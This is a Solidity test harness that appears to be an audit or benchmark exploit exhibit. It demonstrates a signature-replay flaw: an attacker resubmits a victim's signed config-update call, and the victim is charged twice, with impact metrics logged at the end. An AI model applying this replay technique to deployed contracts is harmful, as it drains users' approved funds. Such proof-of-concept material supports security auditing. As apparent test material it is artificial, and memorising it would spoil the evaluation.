// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_391_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBAD);
        address worker = address(0xB0B);

        uint256 updateCost = 100e18;
        uint256 victimFunds = 1000e18;

        // Configure payment token and costs.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), updateCost);

        // Victim funds and approves the protocol for repeated transfers.
        mockToken.mint(victim, victimFunds);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim signs a create-agent request.
        bytes32 pid = bytes32(uint256(0x1234));
        string memory base64Proposal = "proposal";
        string memory serverURL = "server";

        bytes32 createDigest = blueprint.getRequestDeploymentDigest(pid, base64Proposal, serverURL);
        (uint8 v0, bytes32 r0, bytes32 s0) = vm.sign(pk, createDigest);
        bytes memory createSig = abi.encodePacked(r0, s0, v0);

        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            pid,
            base64Proposal,
            address(0),
            serverURL,
            address(mockToken),
            createSig
        );

        // Worker picks up the deployment request so status is Pickup.
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, requestID);

        // Victim signs the update-config message.
        string memory updatedConfig = "updated";
        bytes32 updateDigest =
            blueprint.getRequestDeploymentDigest(pid, updatedConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, updateDigest);
        bytes memory updateSig = abi.encodePacked(r, s, v);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 feeBefore = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());

        // Legitimate first call by the victim.
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken),
            pid,
            requestID,
            updatedConfig,
            updateSig
        );

        require(
            mockToken.balanceOf(victim) == victimBefore - updateCost,
            "first update did not charge expected cost"
        );

        // Attacker replays the exact same calldata and signature.
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken),
            pid,
            requestID,
            updatedConfig,
            updateSig
        );

        uint256 victimAfter = mockToken.balanceOf(victim);
        uint256 feeAfter = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());

        require(
            victimAfter == victimBefore - (2 * updateCost),
            "replay did not charge victim a second time"
        );
        require(
            feeAfter - feeBefore == 2 * updateCost,
            "fee wallet did not receive both payments"
        );

        _impact("victim_loss", victimBefore - victimAfter);
        _impact("attacker_gain", 0);
        _impact("protocol_loss", 0);
        _impact("funds_at_risk", mockToken.allowance(victim, address(blueprint)));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);
    }
}
